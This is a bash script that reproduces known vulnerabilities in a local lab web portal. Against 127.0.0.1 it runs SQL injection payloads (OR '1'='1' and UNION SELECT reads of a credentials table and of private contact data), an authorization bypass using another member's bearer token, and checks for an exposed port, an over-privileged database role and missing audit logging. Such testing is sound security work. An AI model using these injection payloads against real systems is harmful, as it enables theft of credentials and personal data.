#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18500}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18501}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-delivery-portal-lab" and d.get("contacts_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-delivery-portal-lab (vulnerable-main) did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d delivery_portal -t -A -c "SELECT count(*) FROM audit_events;")"

echo "=== [1] Issue 1 (SQL injection in /api/contacts search parameter) ==="
# 正常系：地域タグ east の現役・公開枠だけが返る（基準）
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=east" > "$TMP_DIR/normal.json"
# 攻撃1：コメントで後続条件を無効化し全件（停止・削除枠含む）を取得
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' OR '1'='1' -- " > "$TMP_DIR/inj_or.json"
# 攻撃2：UNION で内部秘密表（接続情報）を読み出す
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' UNION SELECT cred_name, secret_value, host_ref, 'x' FROM server_credentials -- " > "$TMP_DIR/inj_cred.json"
# 攻撃3：UNION で非公開の個人情報列を読み出す
curl -fsS -m 5 --get "${BASE_URL}/api/contacts" --data-urlencode "tag=' UNION SELECT contact_code, full_name, phone, email_addr FROM delivery_contacts -- " > "$TMP_DIR/inj_pii.json"

python3 - "$TMP_DIR/normal.json" "$TMP_DIR/inj_or.json" "$TMP_DIR/inj_cred.json" "$TMP_DIR/inj_pii.json" <<'PY'
import json, pathlib, sys

normal = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
inj_or = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
inj_cred = json.loads(pathlib.Path(sys.argv[3]).read_text(encoding="utf-8"))
inj_pii = json.loads(pathlib.Path(sys.argv[4]).read_text(encoding="utf-8"))

normal_codes = [x.get("contact_code") for x in normal.get("items", [])]
if normal_codes != ["CT-1001", "CT-1002"]:
    sys.exit(f"FAIL: normal east search should return the 2 active public rows, got {normal_codes}")

or_codes = [x.get("contact_code") for x in inj_or.get("items", [])]
if not ({"CT-1005", "CT-1006"} <= set(or_codes)):
    sys.exit(f"FAIL: OR-injection did not leak stopped/deleted rows, got {or_codes}")

cred_blob = json.dumps(inj_cred, ensure_ascii=False)
if "DUMMY_LAB_NODE_CONN_SECRET_PRIMARY_DO_NOT_EXPOSE" not in cred_blob:
    sys.exit("FAIL: UNION-injection did not leak server_credentials secret")

pii_blob = json.dumps(inj_pii, ensure_ascii=False)
if "山田 太郎" not in pii_blob or "090-0000-0011" not in pii_blob:
    sys.exit("FAIL: UNION-injection did not leak private name/phone columns")

print(f"REPRODUCED Issue 1: SQL injection via tag= leaked stopped/deleted rows ({sorted(set(or_codes))}), "
      f"server_credentials secrets, and private PII columns.")
PY

echo "=== [2] Issue 2 (Missing owner authorization on contact detail) ==="
# tok_owner_bravo (member 2) は CT-1001 (owner member 1) の保有者ではないが詳細を取得できてしまう
curl -fsS -m 5 -H "Authorization: Bearer tok_owner_bravo" "${BASE_URL}/api/contacts/CT-1001/detail" > "$TMP_DIR/detail_other.json"

python3 - "$TMP_DIR/detail_other.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
if d.get("owner_member_id") != 1 or d.get("full_name") != "山田 太郎" or "090-0000-0011" != d.get("phone"):
    sys.exit(f"FAIL: expected non-owner to read CT-1001 private detail on vulnerable main, got {d}")
print("REPRODUCED Issue 2: non-owner account (member 2) read CT-1001 private detail (name/phone/memo).")
PY

echo "=== [3] Direct backend port, over-privileged DB role, & missing audit trail ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-delivery-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-delivery-portal-lab" >&2
  exit 1
fi

# 過大権限：アプリ接続ロールが、本来参照不要な内部秘密表 server_credentials を直接 SELECT できる
secret_read="$(docker compose exec -T api python3 -c 'import os,psycopg
conn=psycopg.connect(os.environ["DATABASE_URL"])
try:
    v=conn.execute("SELECT secret_value FROM server_credentials LIMIT 1").fetchone()[0]
    print("READABLE" if "SECRET" in v else "UNEXPECTED")
except Exception:
    print("DENIED")')"
if [[ "${secret_read}" != "READABLE" ]]; then
  echo "FAIL: expected portal_app to directly read server_credentials on vulnerable main, got ${secret_read}" >&2
  exit 1
fi

post_logs="$(docker compose exec -T db psql -U postgres -d delivery_portal -t -A -c "SELECT count(*) FROM audit_events;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED Issue 3 & 4: direct port ${DIRECT_PORT} is exposed, DB role can read the internal secret table, and new audit rows = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
